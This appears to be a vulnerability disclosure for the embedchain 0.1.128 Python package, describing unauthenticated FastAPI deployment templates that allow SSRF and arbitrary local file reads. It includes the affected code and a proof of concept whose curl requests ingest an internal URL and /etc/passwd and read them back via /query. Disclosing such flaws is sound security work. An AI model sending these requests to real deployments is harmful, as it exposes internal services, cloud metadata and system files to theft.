target: https://pypi.org/project/embedchain/0.1.128/
version: 0.1.128

embedchain 0.1.128 was discovered to ship unauthenticated deployment templates that expose SSRF and
arbitrary local file read. The package contains ready-to-deploy FastAPI applications under
`embedchain/deployment/{modal.com,fly.io,render.com}/app.py`. The `modal.com` template mounts
`/add`, `/query` and `/chat` directly on `embedchain.App` with no authentication, no origin
restriction and no allow-list on the ingested source, so the server fetches arbitrary URLs
(`data_type: "web_page"`, including cloud metadata and internal-only hosts) and reads arbitrary
local files (`data_type: "text_file"`). The content is embedded in the vector store and returned by
`/query`, so the issue is non-blind: whatever was fetched can be read back out.

Affected code (embedchain/deployment/modal.com/app.py:31-51):

    web_app = FastAPI()
    embedchain_app = App(name="embedchain-modal-app")

    @web_app.post("/add")
    async def add(data: AddRequest):
        embedchain_app.add(data.source, data_type)   # no auth, no validation

POC:
```
cp -r $(python -c "import embedchain,os;print(os.path.dirname(embedchain.__file__))")/deployment/modal.com /tmp/poc
cd /tmp/poc && uvicorn app:web_app --host 127.0.0.1 --port 8010

curl -X POST http://127.0.0.1:8010/add -H 'Content-Type: application/json' \
  -d '{"source":"http://127.0.0.1:9300/secret.html","data_type":"web_page"}'   # 200, internal fetch
curl -X POST http://127.0.0.1:8010/add -H 'Content-Type: application/json' \
  -d '{"source":"/etc/passwd","data_type":"text_file"}'                        # 200, local file
curl -X POST http://127.0.0.1:8010/query -H 'Content-Type: application/json' \
  -d '"what does the document say?"'                                           # 200, returns both
```

Request shapes (verified): `data_type` is `"web_page"` / `"text_file"` (`"file"` raises
`ValueError: Cant find the loader for DataType.CUSTOM`), and `/query` is `question: str = Body(...)`,
i.e. the body is a bare JSON string.

CVE-2024-23731 and CVE-2024-23732 are library-level loader bugs (yaml.load / ReDoS); this report is
the unauthenticated deployment app that feeds user-controlled sources into those loaders.
